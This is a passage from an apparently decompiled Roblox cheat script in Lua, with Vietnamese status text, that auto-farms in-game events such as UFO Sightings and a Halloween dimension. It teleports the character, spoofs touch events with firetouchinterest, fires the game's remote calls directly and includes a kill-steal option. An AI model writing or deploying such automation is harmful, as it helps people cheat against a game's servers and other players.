			v17 = tbl17.Spot(v6:FindFirstChildWhichIsA("BasePart", true))
		end

		if v17 then
			tbl17.Status("AutoUFO", "UFO hiếm: phá capsule")
			tbl17.UFO.Move(v17, 8)
			tbl17.Swing()
			task.wait(0.25)
			return true
		end
	end

	return false
end

tbl17.UFO.Run = function()
	local v = tbl17.UFO.Fetch(true)

	if v.Available then
		if v.MetChaser and not v.RockTutorial then
			if v.Unlocked then
				if tbl17.UFO.CollectRock(v) then
					return
				end

				if type(v.Reward) == "table" then
					tbl17.Status("AutoUFO", "UFO: nhận thưởng")
					tbl17.UFO.Move(tbl17.UFO.Position(v.Reward), 10)
					tbl3.Invoke("RF/UFOSightings/Collect", 5, v.Reward.Id)
					return
				end

				if type(v.Interior) == "table" and tbl17.UFO.Interior(v) then
					return
				end

				if not v.Event then
					return
				end

				if v.Event.Variant == "Rare" then
					tbl17.Status("AutoUFO", "UFO hiếm: lên tàu")
					local v2 = tbl17.UFO.Position(v.Ufo)

					if v2 then
						tbl17.UFO.Move(v2 - Vector3.new(0, 39, 0), 12)
					end

					task.wait(0.5)
					return
				end

				if v.Decoded then
					if not v.Complete then
						tbl17.UFO.Deliver(v)
					end

					return
				end

				tbl17.UFO.Search()
				return
			end

			tbl17.UFO.Repair()
			return
		end

		tbl17.Status("AutoUFO", "UFO: nói chuyện Alien Chaser")
		tbl17.UFO.Move(tbl17.UFO.Station(), 12)
		tbl3.Invoke("RF/UFOSightings/Talk", 5)
		task.wait(0.5)
		return
	end
end

tbl17.Add("UFO", 92, "AutoUFO", function()
	local v = tbl17.UFO.Fetch()
	return tbl17.Want("AutoUFO") and v.Available == true and tbl6.Alive()
end, tbl17.UFO.Run, true)

tbl17.Chore("UFO trade", 3, function()
	local v = tbl17.UFO.Fetch()
	local autoUFOTrade = tbl.AutoUFOTrade
	local flag

	if autoUFOTrade then
		local unlocked = v.Unlocked

		if unlocked then
			local n = tonumber(v.SpaceRocks) or 0
			local num = tonumber(v.RockCost)
			local v2, huge

			if num then
				v2 = n
				huge = num
			else
				v2 = n
				huge = math.huge
			end

			flag = v2 >= huge
		else
			flag = unlocked
		end
	else
		flag = autoUFOTrade
	end

	return flag
end, function()
	tbl3.Invoke("RF/UFOSightings/Trade", 5, tbl17.UFO.Fetch(true).RockCost)
end)

tbl17.WantsSwap = function()
	return tbl17.Swappy[tbl2.Job or ""] == true
end

tbl17.NeedsReal = function()
	if tbl18.Racing() then
		return true
	end

	if tbl2.Job == "Vào đua" then
		return true
	end

	if tbl2.Job == "The Hollow" then
		return true
	end

	if tbl2.Job == "Trứng đèn đỏ" then
		return not tbl17.Fast("RedLight")
	end
	return false
end

table.insert(tbl2.SwapNeeds, tbl17.WantsSwap)
table.insert(tbl2.SwapVetoes, tbl17.NeedsReal)

tbl17.Refresh = function()
	local v = tbl17.UFO.Fetch()

	if v.Available then
		local text = tbl17.Text
		local v2, ufo

		if v.Event then
			if v.Event.Variant == "Rare" then
				v2 = text
				ufo = "UFO hiếm đang xuất hiện"
			elseif v.Decoded then
				local str = tostring(v.Delivered or 0)
				local v3 = tostring
				local biome = v.Biome
				local v4, v5, str2

				if biome then
					v2 = text
					v4 = str
					v5 = v3
					str2 = biome
				else
					v2 = text
					v4 = str
					v5 = v3
					str2 = ""
				end

				ufo = "Đã giải mã · " .. v4 .. "/3 trứng " .. v5(str2)
			else
				v2 = text
				ufo = "Đang dò tín hiệu"
			end
		elseif v.Unlocked then
			v2 = text
			ufo = "Đã sửa máy · chờ UFO xuất hiện"
		elseif v.MetChaser then
			v2 = text
			ufo = "Chờ sửa máy giải mã"
		else
			v2 = text
			ufo = "Nói chuyện Alien Chaser"
		end

		v2.UFO = ufo
	else
		tbl17.Text.UFO = "Chờ UFO xuất hiện"
	end

	if tbl2.Every("LiveEvents", 15) then
		local FetchRunning, v2 = tbl3.Invoke("RF/LiveEvents/FetchRunning", 5)

		if FetchRunning then
			local v3 = v2

			if type(v3) == "table" then
				tbl17.Running = v3
			end
		end
	end

	if tbl2.Every("EventFlags", 30) then
		tbl18.HollowOn = tbl4.Flag("TheHollowFlags", "ContentEnabled", true) == true
		tbl17.Wars.Cooldown = tonumber(tbl4.Flag("CursedIslandWarsFlags", "LauncherCooldown", 1.2)) or 1.2
	end

	if not tbl17.Star.Current and tbl2.Every("StarState", 30) then
		local AskState, v2 = tbl3.Invoke("RF/ShootingStar/AskState", 4)

		if AskState then
			local v3 = v2

			if type(v3) == "table" and v3.Id ~= nil and not tbl17.Star.Current then
				tbl17.Star.Current = v3
			end
		end
	end

	if Workspace:GetAttribute("Event_CursedIslandWars") == true and tbl2.Every("WarsPoll", 3) then
		local Fetch, v2 = tbl3.Invoke("RF/IslandWars/Fetch", 4)

		if Fetch then
			local v3 = v2

			if type(v3) == "table" then
				tbl17.Wars.Snapshot = v3
			end
		end
	end

	if #tbl17.Mech.Muted > 0 then
		if tbl17.Mech.InArena() then
			if tbl.MechShield then
				if not tbl17.Want("AutoMech") then
					tbl17.Mech.Shield(false)
				end
			else
				tbl17.Mech.Shield(false)
			end
		else
			tbl17.Mech.Shield(false)
		end
	end

	if not tbl18.Racing() and not tbl18.Open() then
		local text = tbl17.Text
		local race

		if tbl18.Tried == tbl18.Round() then
			race = "Đã xong lượt này, chờ lượt sau"
		else
			race = "Chờ Race Rally mở cổng"
		end

		text.Race = race
	end
end

tbl17.Chore("Event tracker", 2, function()
	return true
end, tbl17.Refresh)

tbl17.List = {
	{
		Id = "RaceRally",
		Label = "Race Rally mở cổng",
		Live = function()
			local getAttribute = Workspace.GetAttribute
			return tbl18.Open(), getAttribute(Workspace, "RaceRallyJoinEndsAt")
		end,
	},
	{
		Id = "RaceEvent",
		Label = "Đua xe admin",
		Live = function()
			local ends = tbl17.Ends
			return tbl17.Admin("RaceEvent"), ends("RaceEvent")
		end,
	},
	{
		Id = "TheHollow",
		Label = "The Hollow mở cổng",
		Live = function()
			local getAttribute = Workspace.GetAttribute
			return tbl18.HollowOpen(), getAttribute(Workspace, "TheHollowJoinEndsAt")
		end,
	},
	{
		Id = "RedLightGreenLight",
		Label = "Đèn xanh đèn đỏ",
		Live = function()
			return type(Workspace:GetAttribute("RLGL_Light")) == "string" or tbl17.Admin("RedLightGreenLight"),
				tbl17.Ends("RedLightGreenLight")
		end,
	},
	{
		Id = "ShootingStar",
		Label = "Sao băng",
		Live = function()
			return tbl17.StarLive(), tbl17.Star.Current and tonumber(tbl17.Star.Current.ExpiresAt)
		end,
	},
	{
		Id = "CaptureTheEgg",
		Label = "Cướp trứng",
		Live = function()
			local ends = tbl17.Ends
			return tbl17.Capture.Live(), ends("CaptureTheEgg")
		end,
	},
	{
		Id = "ScrambleBoss",
		Label = "Dr Scramble",
		Live = function()
			return Workspace:GetAttribute("Event_ScrambleBoss") == true or tbl17.Mech.Alive() and tbl17.Ends(
				"ScrambleBoss"
			) ~= nil,
				tbl17.Ends("ScrambleBoss")
		end,
	},
	{
		Id = "ButterflyBloom",
		Label = "Bướm nở",
		Live = function()
			return tbl17.Butterfly.Live == true, tbl17.Ends("ButterflyBloom")
		end,
	},
	{
		Id = "GreatBloom",
		Label = "Great Bloom",
		Live = function()
			return tbl17.Sakura.Live == true, tbl17.Sakura.Ends
		end,
	},
	{
		Id = "CursedIslandWars",
		Label = "Island Wars",
		Live = function()
			local ends = tbl17.Ends
			return Workspace:GetAttribute("Event_CursedIslandWars") == true, ends("CursedIslandWars")
		end,
	},
	{
		Id = "LightVsDarkness",
		Label = "Ánh sáng vs Bóng tối",
		Live = function()
			local ends = tbl17.Ends
			return tbl17.Admin("LightVsDarkness"), ends("LightVsDarkness")
		end,
	},
	{
		Id = "SammyEvent",
		Label = "Sammy",
		Live = function()
			local ends = tbl17.Ends
			return tbl17.Admin("SammyEvent"), ends("SammyEvent")
		end,
	},
	{
		Id = "BeanstalkEvent",
		Label = "Cây đậu thần",
		Live = function()
			local ends = tbl17.Ends
			return tbl17.Admin("BeanstalkEvent"), ends("BeanstalkEvent")
		end,
	},
	{
		Id = "BreakTheChains",
		Label = "Break The Chains",
		Live = function()
			return tbl17.Chains.Live(), nil
		end,
	},
	{
		Id = "UFOSightings",
		Label = "UFO Sightings",
		Live = function()
			local v = tbl17.UFO.Fetch()
			local flag = v.Available == true
			local event = v.Event
			local v2, endsAt

			if event then
				local v3 = v
				v2 = flag
				endsAt = v3.Event.EndsAt
			else
				v2 = flag
				endsAt = event
			end

			return v2, endsAt
		end,
	},
	{
		Id = "TrexRun",
		Label = "Trứng T-Rex",
		Live = function()
			local ends = tbl17.Ends
			return tbl17.Trex.Live(), ends("TrexRun")
		end,
	},
	{
		Id = "MonsterEvent",
		Label = "Sự kiện quái vật",
		Live = function()
			local ends = tbl17.Ends
			return tbl17.Monster.Live(), ends("MonsterEvent")
		end,
	},
}

tbl17.Summary = function()
	local tbl26 = {}
	local tbl27 = {}
	local v, v2, v3 = ipairs(tbl17.List)
	local v4 = __geniter_packed(v, v2, v3)

	while true do
		local v7 = table.pack(v4())

		if not v7[1] then
			break
		end

		local v8 = (v7[2])[2]
		local ok, result, result2 = pcall(v8.Live)
		tbl27[v8.Id] = true

		if ok then
			local v9 = v4

			local v14 = result2
			local v15 = result
			local v16 = v9

			if v15 then
				table.insert(tbl26, "• " .. v8.Label .. tbl17.Left(tonumber(v14)))
				v4 = v16
			else
				v4 = v16
			end
		end
	end

	local v7, v8, v9 = pairs(tbl17.Running)
	local v10 = __geniter_packed(v7, v8, v9)

	while true do
		local v11 = table.pack(v10())

		if not v11[1] then
			break
		end

		local v12 = (v11[2])[1]
		local v13 = (v11[2])[2]

		if not tbl27[v12] and tbl17.Ends(v12) then
			table.insert(tbl26, "• " .. tostring(v12) .. tbl17.Left(v13))
		end
	end

	if tbl18.Racing() then
		table.insert(tbl26, 1, "• Bạn đang trong cuộc đua")
	end

	if #tbl26 == 0 then
		return "Không có sự kiện nào đang diễn ra"
	end
	return table.concat(tbl26, "\n")
end

tbl17.Paint = function()
	if not tbl17.Panels then
		return
	end
	local D, a = pairs, tbl17.Panels
	for j, Y in D(a) do
		local N = j == "Live" and tbl17.Summary() or tbl17.Text[j]
		if N and tbl17.Shown["@" .. j] ~= N then
			tbl17.Shown["@" .. j] = N
			pcall(Y.SetDesc, N)
		end
	end
	a, D = pairs, tbl17.Notes
	for j, Y in a(D) do
		local N, o = tbl25.Elements[j], os.clock() - Y.At > 20 and tbl2.JobKeys[j] ~= tbl2.Job
		local S = o and "" or Y.Text
		if N and N.Status and tbl17.Shown[j] ~= S then
			tbl17.Shown[j] = S
			pcall(N.Status, S)
		end
	end
	while true do
		a = #tbl17.Alerts
		if not (a > 0) then
			break
		end
		D = table.remove(tbl17.Alerts, 1)
		tbl2.Notify(D[1], D[2], "sparkles", "Purple")
	end
end
tbl2.Loop(1.5, tbl17.Paint)

tbl25.After.AutoEvents = function(arg)
	if arg then
		return
	end

	if tbl17.Mine[tbl2.Job or ""] then
		for k, jobKey in pairs(tbl2.JobKeys) do
			if jobKey == tbl2.Job and tbl[k] == true then
				return
			end
		end

		tbl7.Cancel()
		return
	end
end

tbl25.After.RedLightStop = function()
	tbl17.Freeze()
end

tbl.AutoHalloweenStack = false
tbl.HideTransitions = true
tbl.AutoHalloweenEggs = false
tbl.HalloweenMaxZone = 3
tbl.HalloweenRoyal = true
tbl.HalloweenDropHop = true
tbl.HalloweenHopStep = 100
tbl.HalloweenDrops = 2
tbl.HalloweenDropSettle = 0.3
tbl.HalloweenRunSpeed = 1.5
tbl.HalloweenEggCamp = true
tbl.AutoHalloweenBuyEgg = false
tbl.HalloweenBuyLimit = 20
tbl.AutoHalloweenMonsters = false
tbl.HalloweenKS = true
tbl.AutoFish = false
tbl.AutoPumpkinMoon = false
tbl.AutoGhostDog = false
tbl.AutoManorKey = false
tbl.AutoPumpkinBoss = false
tbl.PumpkinShield = true
tbl.AutoPumpkinMastery = false
tbl.AutoGhostBoss = false
tbl.AutoTrain = false
tbl.TrainTradeSouls = true
tbl.TrainReturn = true
tbl19.Losses = {}
tbl19.Skip = {}
tbl19.Until = {}
tbl19.Notes = {}
tbl19.Shown = {}
tbl19.Notices = {}
tbl19.Drops = {}
tbl19.Muted = {}
tbl19.Prompts = {}
tbl19.SuckAt = {}
tbl19.Kills = 0
tbl19.Delivered = 0
tbl19.Lost = 0
tbl19.Fished = 0
tbl19.KeyCasts = 0
tbl19.Ponds = {}
tbl.FishSpot = "Tự chọn"
tbl19.Pumpkins = 0
tbl19.Shots = 0
tbl19.EnteredAt = 0
tbl19.LostAt = 0
tbl19.Text = "Đang tải..."
tbl19.EggTokens = { 25, 50, 100 }
tbl19.MonsterTokens = { Large = 65, Medium = 28, Small = 12 }
tbl19.GhostRank = { VengefulSpirit = 3, HauntedSpirit = 2, LostSpirit = 1 }
tbl19.DogStages = { "Chưa gặp chó", "Tìm kỷ vật", "Gặp ngư dân", "Câu chó", "Xong" }
tbl19.Artifacts = { "Collar", "Bone", "Toy", "Photo" }
tbl19.RayFolders = { "Zones", "Ghosts", "WorldEggs", "Monsters", "RunawayPumpkins" }

tbl19.Probes = {
	Vector3.zero,
	Vector3.new(6, 0, 0),
	Vector3.new(-6, 0, 0),
	Vector3.new(0, 0, 6),
	Vector3.new(0, 0, -6),
}

tbl19.On = function(arg)
	return tbl.AutoHalloweenStack == true or tbl[arg] == true
end

tbl19.Note = function(arg, halloween)
	tbl19.Notes[arg] = halloween
	tbl2.Say("Halloween: " .. halloween)
	tbl2.Island(arg, halloween, "Halloween")
end

tbl19.Map = function()
	return Workspace:FindFirstChild("HalloweenDimension")
end

tbl19.Inside = function()
	return Players.LocalPlayer:GetAttribute("InHalloweenDimension") == true
end

tbl19.Carrying = function()
	return Players.LocalPlayer:GetAttribute("HalloweenCarrying") == true
end

tbl19.Open = function()
	if Workspace:GetAttribute("LiveEventFlag_HalloweenDimensionContentEnabled") == true then
		return true
	end
	return tbl4.Flag("HalloweenDimensionFlags", "ContentEnabled", false) == true
end

tbl19.Eligible = function()
	local n = tonumber(tbl4.Flag("HalloweenDimensionFlags", "SpeedPowerRequirement", 2500000)) or 2500000
	return (tonumber(tbl5.Get().SpeedPower) or 0) >= n
end

tbl19.Realm = function()
	local attribute = Players.LocalPlayer:GetAttribute("TrainEventPhase")

	if attribute ~= nil and attribute ~= "Home" then
		return "Train"
	end

	if tbl19.Inside() then
		return "Dimension"
	end
	return "World"
end

tbl19.Busy = function()
	return tbl19.Realm() == "Train" or tbl19.Carrying()
end

tbl19.CanInside = function()
	if tbl19.Inside() then
		return true
	end

	if os.clock() < (tbl19.Until.Enter or 0) then
		return false
	end

	if tbl11.Carrying then
		return false
	end

	if tbl19.Realm() ~= "World" then
		return false
	end

	if tbl19.Open() then
		return tbl19.Eligible()
	end
	return false
end

tbl19.Full = function()
	if tbl.StopWhenFull == false then
		return false
	end
	local Eggs = tbl4.Require("Shared.Types.Eggs")
	local n

	if type(Eggs) == "table" then
		n = tonumber(Eggs.MAX_INVENTORY) or 115
	else
		n = 115
	end

	local eggInventory = tbl5.Get().EggInventory
	local v = pairs
	local v2, tbl26

	if type(eggInventory) == "table" then
		local v3 = eggInventory
		v2 = v
		tbl26 = v3 or {}
	else
		v2 = v
		tbl26 = {}
	end

	local v3, v4, v5 = v2(tbl26)
	local n2 = 0

	for k in v3, v4, v5 do
		n2 += 1
	end

	return n2 >= n
end

tbl19.Pos = function(arg)
	if arg:IsA("BasePart") then
		return arg.Position
	end

	if arg:IsA("Attachment") then
		return arg.WorldPosition
	end

	if arg:IsA("Model") then
		return arg:GetPivot().Position
	end
	local basePart = arg:FindFirstChildWhichIsA("BasePart", true)
	return basePart and basePart.Position
end

tbl19.Box = function(arg)
	if arg:IsA("BasePart") then
		return arg.CFrame, arg.Size
	end

	if arg:IsA("Model") then
		return arg:GetBoundingBox()
	end
	local basePart = arg:FindFirstChildWhichIsA("BasePart", true)
	if basePart then
		return basePart.CFrame, basePart.Size
	end
	return nil
end

tbl19.InBox = function(arg, arg2)
	local v, v2 = tbl19.Box(arg)

	if not v then
		return false
	end

	local v3 = v
	local v4 = v2
	local v5 = v3:PointToObjectSpace(arg2)
	local n = v4.X / 2
	local flag = math.abs(v5.X) <= n
	local flag2

	if flag then
		local n2 = v4.Z / 2
		flag2 = math.abs(v5.Z) <= n2
	else
		flag2 = flag
	end

	return flag2
end

tbl19.Floor = function(arg)
	local v, v2 = tbl19.Box(arg)

	if not v then
		return nil
	end

	if v2.Y > 12 then
		return v.Position.Y - v2.Y / 2 + 4
	end
	return v.Position.Y + v2.Y / 2 + 3
end

tbl19.Inner = function(arg, arg2)
	local v, v2 = tbl19.Box(arg)

	if not v then
		return nil
	end

	local v3 = v
	local v4 = v3:PointToObjectSpace(arg2)
	local max = math.max
	local n = v2.X / 2 - 25
	local n2 = math.clamp(v4.X, -math.max(v2.X / 2 - 25, 0), max(n, 0))
	local max2 = math.max
	local n3 = v2.Z / 2 - 40
	local n4 = math.clamp(v4.Z, -math.max(v2.Z / 2 - 40, 0), max2(n3, 0))
	local v5 = v3:PointToWorldSpace(Vector3.new(n2, 0, n4))
	local z = v5.Z
	return Vector3.new(v5.X, tbl19.Floor(arg), z)
end

tbl19.Safe = function()
	local zones = tbl19.Map()
	zones = zones and zones:FindFirstChild("Zones")
	return zones and zones:FindFirstChild("SafeZone")
end

tbl19.ZoneOf = function(arg)
	local zones = tbl19.Map()
	zones = zones and zones:FindFirstChild("Zones")

	if not zones then
		return 1
	end

	local n = 1
	local n2 = -1

	local n4 = 4 + n2
	local n5 = 4 + n2

	while true do
		local v = zones:FindFirstChild("Zone" .. n5)

		if v then
			local v2 = n
			local v3 = n2

			local v5 = n4
			local v6 = v2
			local v7 = v3

			if tbl19.InBox(v, arg) then
				return n5
			end
			n4 = v5
			n = v6
			n2 = v7
		end

		local v2 = n4

		if n4 + n2 >= n then
			n4 += n2
			n5 = v2 + n2
			continue
		end

		break
	end

	return 1
end

tbl19.Params = function()
	if tbl19.RayParams then
		local rayAt = tbl19.RayAt
		if os.clock() - rayAt < 2 then
			return tbl19.RayParams
		end
	end

	local v = tbl19.Map()
	local tbl26 = { Players.LocalPlayer.Character }
	local v2, v3, v4 = ipairs(tbl19.RayFolders)

	for _, v7 in v2, v3, v4 do
		local v8, v9, v10, v11, v12

		if v then
			v8 = v:FindFirstChild(v7)
		else
			v8 = v
		end

		if v8 then
			table.insert(tbl26, v8)
		end
	end

	local v7 = tbl26
	local raycastParams = RaycastParams.new()
	raycastParams.FilterType = Enum.RaycastFilterType.Exclude
	raycastParams.RespectCanCollide = true
	raycastParams.FilterDescendantsInstances = v7
	tbl19.RayParams = raycastParams
	tbl19.RayAt = os.clock()
	return raycastParams
end

tbl19.Ground = function(D)
	local M = Workspace:Raycast(D + Vector3.new(0, 300, 0), Vector3.new(0, -600, 0), tbl19.Params())
	return M and M.Position.Y
end

tbl19.Clear = function(arg, arg2)
	local v, v2, v3 = ipairs(tbl19.Probes)

	for _, v6 in v, v2, v3 do
		local v7 = tbl19.Ground(arg + v6)

		if not v7 then
			return false
		end

		local v11 = v7

		if v11 > arg2 then
			return false
		end

		continue
	end

	return true
end

tbl19.Cruise = function(arg, arg2)
	local n = (arg2 - arg) * Vector3.new(1, 0, 1)
	local n2 = arg.Y - 3
	if n.Magnitude < 1 then
		return n2 + 10
	end
	local magnitude = n.Magnitude
	local n3 = -8
	local n4 = magnitude + 0
	local n5 = 8

	while true do
		local v = n3

		if not (n3 + n5 <= n4) then
			break
		end

		local n7 = n3 + n5
		local max = math.max
		local v2 = tbl19.Ground(arg + n.Unit * (v + n5))
		local v3, v4, v5, v6, v7, v8, v9

		if v2 then
			local v10 = n2
			local v11 = n7
			local v12 = n4
			local v13 = n5

			v3 = max
			v4 = v10
			v5 = v2
			v6 = v11
			v7 = v12
			v8 = v13
		else
			local v10 = n2
			local v11 = n7
			local v12 = n4
			local v13 = n5

			v3 = max
			v4 = v10
			v5 = v10
			v6 = v11
			v7 = v12
			v8 = v13
		end

		n2 = v3(v4, v5)
		n3 = v6
		n4 = v7
		n5 = v8
	end

	return n2 + 10
end

tbl19.Tool = function(arg, arg2)
	local localPlayer = Players.LocalPlayer
	local v = nil

	for _, v2 in pairs({ localPlayer.Character, localPlayer:FindFirstChildOfClass("Backpack") }) do
		for _, child in ipairs(v2:GetChildren()) do
			if child:IsA("Tool") and child:GetAttribute(arg) == arg2 then
				if v then
					if child.Parent == localPlayer.Character then
						v = child
					end
				else
					v = child
				end
			end
		end
	end

	return v
end

tbl19.Equip = function(arg)
	local v = tbl6.Character()
	local v2 = tbl6.Humanoid()

	if not v then
		return false
	end

	if not v2 then
		return false
	end

	if arg.Parent == v then
		return true
	end
	v2:EquipTool(arg)
	tbl19.EquippedAt = os.clock()
	task.wait(0.1)
	return arg.Parent == v
end

tbl19.Touch = function(arg)
	local v = tbl6.Root()

	if v then
		if not firetouchinterest then
			return
		end

		pcall(firetouchinterest, v, arg, 0)
		task.wait(0.05)
		pcall(firetouchinterest, v, arg, 1)
		return
	end
end

tbl19.Wait = function(arg, arg2)
	local now = os.clock()

	while tbl2.Running do
		if os.clock() - now < arg then
			if arg2() then
				return true
			end
			task.wait(0.2)
			continue
		end

		break
	end

	return arg2()
end

tbl19.Clock = function(arg)
	local n = math.max(math.floor(arg), 0)
	return string.format("%d:%02d", n // 60, n % 60)
end

tbl19.Clone = function()
	local now = os.clock()

	while true do
		tbl19.CloneAt = os.clock()

		if tbl7.Swapped() then
			return true
		else
			task.wait(0.1)
			if os.clock() - now > 2.5 then
				break
			end

			if tbl6.Alive() then
				continue
			end
			break
		end
	end

	return tbl7.Swapped()
end

tbl19.Go = function(arg, arg2)
	local v = tbl6.Root()

	if not v then
		return false
	end

	if tbl19.Realm() == "World" then
		return tbl7.GoTo(arg, nil, { Slack = arg2 or 4, Budget = 40 }) == "arrived"
	end

	if tbl19.Clone() then
		local v2 = tbl6.Character()

		if
			(v.Position - arg).Magnitude > 60
			and tbl7.Hop(tbl7.Path(v.Position, arg, 250), 0.06, function()
					return tbl6.Character() == v2 and tbl6.Alive()
				end)
				~= "arrived"
		then
			return false
		end

		if tbl6.Character() ~= v2 then
			return false
		end

		if not tbl6.Alive() then
			return false
		end

		tbl7.HoldAt(CFrame.new(arg), 0.12)
		local v3 = tbl6.Root()
		return v3 ~= nil and (v3.Position - arg).Magnitude < 25
	end

	tbl19.Note("AutoTrain", "Chờ thân ảo để di chuyển")
	return false
end

tbl19.Near = function(arg, arg2)
	local v = tbl6.Root()

	if v then
		local n = (v.Position - arg) * Vector3.new(1, 0, 1)
		local unit

		if n.Magnitude > 0.1 then
			unit = n.Unit or Vector3.new(1, 0, 0)
		else
			unit = Vector3.new(1, 0, 0)
		end

		local n2 = arg + unit * arg2
		local v2

		if (v.Position - n2).Magnitude > 60 then
			v2 = n2
			tbl19.Go(v2)
		else
			v2 = n2
		end

		local v3 = tbl6.Root()

		if not v3 then
			return
		end

		v3.CFrame = CFrame.lookAt(v2, Vector3.new(arg.X, v2.Y, arg.Z))
		v3.AssemblyLinearVelocity = Vector3.zero
		return
	end
end

tbl19.Swing = function(arg)
	local IsBat = tbl19.Tool("IsBat", true)

	if not IsBat then
		return false
	end

	if IsBat:GetAttribute("CooldownActive") == true then
		return true
	end

	if os.clock() - (tbl19.SwungAt or 0) < arg then
		return true
	end

	if not tbl19.Equip(IsBat) then
		return false
	end

	if os.clock() - (tbl19.EquippedAt or 0) < 0.4 then
		return true
	end
	tbl19.SwungAt = os.clock()
	tbl2.Swings = (tbl2.Swings or 0) + 1
	tbl3.Fire(
		"RE/BatSwing/Trigger",
		nil,
		string.format(
			"%d:%d:%d",
			Players.LocalPlayer.UserId,
			tbl2.Swings,
			math.floor(Workspace:GetServerTimeNow() * 1000)
		)
	)
	return true
end

tbl19.Suck = function(arg, arg2)
	if os.clock() - (tbl19.SuckAt[arg] or 0) < 0.25 then
		return
	end
	tbl19.SuckAt[arg] = os.clock()
	tbl3.Fire(arg, true, arg2)
end

tbl19.StopSuck = function(arg)
	if tbl19.SuckAt[arg] then
		tbl19.SuckAt[arg] = nil
		tbl3.Fire(arg, false)
		return
	end
end

tbl19.Enter = function()
	if tbl19.Inside() then
		return true
	end
	local v = tbl7.Portal()

	if v then
		tbl19.Note("AutoHalloweenStack", "Đang vào chiều không gian")
		local v2 = tbl6.Root()

		if v2 and v2.Anchored then
			tbl3.Invoke("RF/Treadmill/AskDoff", 3)
			task.wait(0.3)
		end

		tbl7.Entering = true
		tbl7.GuardPortal()
		pcall(tbl7.GoTo, v.Position, nil, { Slack = 4, Budget = 45, Abort = tbl19.Inside })
		local n = 3
		local n2 = 1
		local n3 = 0 + n2
		local v3, fails

		if tbl19.Inside() then
			tbl7.Entering = false
			tbl7.GuardPortal()

			if not tbl19.Inside() then
				v3 = tbl19
				fails = tbl19.Fails or 0
				v3.Fails = fails + 1
				tbl19.Until.Enter = os.clock() + math.min(10 * tbl19.Fails, 60)
				tbl19.Note("AutoHalloweenStack", "Vào cổng hụt, thử lại sau")
				return false
			end
		else
			tbl19.Touch(v)
			tbl19.Wait(3, tbl19.Inside)
			local n4 = n3 + n2

			while not tbl19.Inside() do
				tbl19.Touch(v)
				tbl19.Wait(3, tbl19.Inside)

				if n4 + n2 <= n then
					n4 += n2
				else
					break
				end
			end

			tbl7.Entering = false
			tbl7.GuardPortal()

			if not tbl19.Inside() then
				v3 = tbl19
				fails = tbl19.Fails

				if not fails then
					fails = 0
					v3.Fails = fails + 1
					tbl19.Until.Enter = os.clock() + math.min(10 * tbl19.Fails, 60)
					tbl19.Note("AutoHalloweenStack", "Vào cổng hụt, thử lại sau")
					return false
				end

				v3.Fails = fails + 1
				tbl19.Until.Enter = os.clock() + math.min(10 * tbl19.Fails, 60)
				tbl19.Note("AutoHalloweenStack", "Vào cổng hụt, thử lại sau")
				return false
			end
		end

		tbl19.Fails = 0
		tbl19.Entered = true
		tbl19.EnteredAt = os.clock()

		if not tbl19.Tutorial then
			tbl19.Tutorial = true
			task.spawn(tbl3.Invoke, "RF/HalloweenDimension/AskTutorialSeen", 5)
		end

		task.wait(1)
		return true
	end

	tbl19.Note("AutoHalloweenStack", "Không thấy cổng Halloween")
	tbl19.Until.Enter = os.clock() + 15
	return false
end

tbl19.Exit = function()
	local portalHome = tbl19.Map()

	if portalHome then
		portalHome = portalHome:FindFirstChild("PortalHome", true) or portalHome:FindFirstChild("ExitPortal", true)
	end

	if not portalHome then
		return nil
	end

	local portal = portalHome:FindFirstChild("Portal") or portalHome:FindFirstChild("Hitbox", true)

	if portal and portal:IsA("BasePart") then
		return portal
	end

	local touchTransmitter = portalHome:FindFirstChildWhichIsA("TouchTransmitter", true)
	local parent

	if touchTransmitter then
		parent = touchTransmitter.Parent or portalHome:FindFirstChildWhichIsA("BasePart", true)
	else
		parent = portalHome:FindFirstChildWhichIsA("BasePart", true)
		return parent
	end

	return parent
end

tbl19.Leave = function()
	if not tbl19.Inside() then
		return true
	end

	if tbl19.Carrying() then
		return false
	end
	local v = tbl19.Exit()

	if v then
		tbl19.Note("AutoHalloweenStack", "Đang rời chiều không gian")
		tbl19.Go(v.Position)
		local n = 3
		local n2 = 1
		local n3 = 0 + n2
		tbl19.Touch(v)

		if not tbl19.Wait(3, function()
			return not tbl19.Inside()
		end) then
			tbl19.Go(v.Position)
			local n4 = n3 + n2

			while true do
				tbl19.Touch(v)

				if tbl19.Wait(3, function()
					return not tbl19.Inside()
				end) then
					tbl19.Entered = false
					tbl19.Until.Enter = os.clock() + 20
					tbl7.GuardPortal()
					task.wait(1)
					tbl7.GoTo(tbl7.Home(), nil, { Slack = 6, Budget = 8 })
					return true
				else
					tbl19.Go(v.Position)
					if n4 + n2 <= n then
						n4 += n2
						continue
					end
					break
				end
			end

			tbl19.Until.Leave = os.clock() + 10
			return false
		end

		tbl19.Entered = false
		tbl19.Until.Enter = os.clock() + 20
		tbl7.GuardPortal()
		task.wait(1)
		tbl7.GoTo(tbl7.Home(), nil, { Slack = 6, Budget = 8 })
		return true
	end

	tbl19.Until.Leave = os.clock() + 15
	tbl19.Note("AutoHalloweenStack", "Không thấy cổng về")
	return false
end

tbl19.Health = function(arg)
	local hitbox = arg:FindFirstChild("Hitbox")

	if not hitbox then
		return nil
	end

	local v = tonumber
	local getAttribute = hitbox.GetAttribute
	return tonumber(hitbox:GetAttribute("Health")), v(getAttribute(hitbox, "MaxHealth"))
end

tbl19.Finisher = function(arg)
	local v, v2 = tbl19.Health(arg)

	if not v then
		return false
	end

	if not v2 then
		return false
	end

	local n = tonumber(tbl4.Flag("HalloweenDimensionFlags", "MonsterHitDamage", 100)) or 100
	local flag = v > 0
	local flag2

	if flag then
		flag2 = v < v2 and v <= n
	else
		flag2 = flag
	end

	return flag2
end

tbl19.MonsterScore = function(arg, arg2, arg3)
	if not arg:IsA("Model") then
		return nil
	end

	if not arg:IsDescendantOf(arg2) then
		return nil
	end

	if arg:GetAttribute("KilledBy") ~= nil then
		return nil
	end

	local v = tbl19.Health(arg)

	if v and v <= 0 then
		return nil
	end

	local n = tbl19.MonsterTokens[arg:GetAttribute("MonsterSize")] or 12
	local n2, position

	if tbl.HalloweenKS then
		if tbl19.Finisher(arg) then
			n2 = 1000000
		else
			n2 = 0
		end
	else
		n2 = 0
		position = arg3.Position
		return n2 + n * 10 - (arg:GetPivot().Position - position).Magnitude / 20
	end

	position = arg3.Position
	return n2 + n * 10 - (arg:GetPivot().Position - position).Magnitude / 20
end

tbl19.Monster = function()
	local v = tbl6.Root()
	local v2 = tbl19.Map()

	if not v then
		return nil
	end

	if not v2 then
		return nil
	end

	local v3, v4, v5 = ipairs(CollectionService:GetTagged("HalloweenMonster"))
	local n = -math.huge
	local v6 = nil

